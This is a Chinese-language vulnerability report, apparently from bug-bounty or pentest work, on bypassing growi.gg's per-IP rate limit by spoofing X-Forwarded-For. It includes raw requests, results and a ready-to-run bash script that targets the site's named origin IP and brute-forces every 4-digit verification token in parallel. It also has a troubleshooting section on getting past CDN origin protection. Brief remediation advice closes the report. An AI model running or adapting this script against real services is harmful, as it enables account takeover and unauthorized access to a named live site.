## growi.gg — X-Forwarded-For 信任导致的限流完全绕过

### 0. 结论
源站（直连，不经 CDN）限流中间件以客户端可伪造的 `X-Forwarded-For` 作为限流键，
全站按 IP 的 **5 次 / 60 秒** 频控可被无限轮换绕过，无需换出口 IP / 代理池。
受影响：`/api/auth/credentials/verify`、`/api/auth/credentials/request`、`/api/auth/login`
等所有按 IP 限流的认证端点。

### 1. 前置条件
- 源站 IP 可达（直连），证书 CN 与主域不一致，需 `-k`。
- 任意有效用户 JWT（`x-auth-token`），用于 verify 接口；login/request 端点可匿名。

### 2. 原始请求（基线，证明源站自身限流）
```
POST /api/auth/credentials/verify HTTP/2
Host: growi.gg
x-auth-token: <JWT>
Content-Type: application/json

{"userId":"<USER_ID>","token":"0001"}
```
第 1-4 发：`HTTP 500 {"success":false,"error":{"message":"Your provided token is invalid."}}`
响应头 `ratelimit-remaining: 3 → 0`
第 5 发：`HTTP 429 {"success":false,"error":{"message":"Too many requests, please try again later."}}`
响应头 `ratelimit-policy: 5;w=60`
→ 说明 CDN 不是唯一限流层，源站自身也按出口 IP 计数。

### 3. 绕过请求（每发一个不同 XFF）
```
POST /api/auth/credentials/verify HTTP/2
Host: growi.gg
x-auth-token: <JWT>
X-Forwarded-For: 198.51.100.101      ← 每发递增
Content-Type: application/json

{"userId":"<USER_ID>","token":"1218"}
```
结果：12/12 全部 HTTP 500 被服务端处理、零 429，每次 `ratelimit-remaining` 恒为 `4`
（即每个伪造 IP 都拿到一份全新配额）。其中 `token=1218` 返回
`HTTP 200 {"success":true}` —— 绕过可用于真实凭据命中。

### 4. 并发验证
- P10 并发 100 发：25 秒内无一个 429。
- P30 并发 300 发：26 秒内 299 发 500 + 1 发 200，无任何 429。
→ 可支撑 4 位 token（10^4）空间的在线爆破。

### 5. 复现脚本
```bash
ORIGIN=206.189.127.191
JWT='<JWT>'
UID='<USER_ID>'

# 基线：同 IP 连发（应看到 remaining 3→0 后 429）
for i in 1 2 3 4 5; do
  curl -sk --noproxy '*' -D- -o /dev/null \
    --resolve growi.gg:443:$ORIGIN \
    -X POST https://growi.gg/api/auth/credentials/verify \
    -H 'Content-Type: application/json' -H "x-auth-token: $JWT" \
    -d "{\"userId\":\"$UID\",\"token\":\"000$i\"}" | grep -iE 'HTTP/|ratelimit-'
done

# 绕过：每发递增 XFF，30 并发
seq -w 0 9999 | xargs -P 30 -I{} sh -c "
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} {}%{http_code}\n' \
    --resolve growi.gg:443:$ORIGIN \
    -X POST https://growi.gg/api/auth/credentials/verify \
    -H 'Content-Type: application/json' -H \"x-auth-token: $JWT\" \
    -H \"X-Forwarded-For: 198.51.100.{}\" \
    -d '{\"userId\":\"$UID\",\"token\":\"{} \"}'"
```

### 6. 判据（三条同时成立才算绕过）
1. 不带 XFF 的基线出现 `429` + `ratelimit-policy: 5;w=60`。
2. 换 XFF 后同一出口 IP 不再出现 429，且每次 `ratelimit-remaining` 都是 4（=每次重置）。
3. 并发下（≥30）持续无 429，吞吐与并发数成正比。

### 7. 常见失败原因
- 走了 CDN：CF 会重写 XFF，最左值未必被信任 → 必须直连源站 IP。
- 换 XFF 仍 429：限流键取 `CF-Connecting-IP` / socket 地址，或 trust proxy 设为固定跳数。
- 直连 403/522：CF 已开启回源保护（IP 白名单 / mTLS），本打法失效，需重新找源站或走 CF 直打。
- 端点选错：有的路径在源站根本没有限流中间件，需逐个端点探 `ratelimit-*` 响应头。

### 8. 修复建议
限流键改为经可信代理链校验后的真实客户端 IP（Express `trust proxy` 设为具体跳数/网段），
并在 CDN 回源侧固定注入 `CF-Connecting-IP` 且忽略客户端自带 XFF；对认证类端点加服务端 captcha
与按 userId/账号维度的限流，而非仅按 IP。
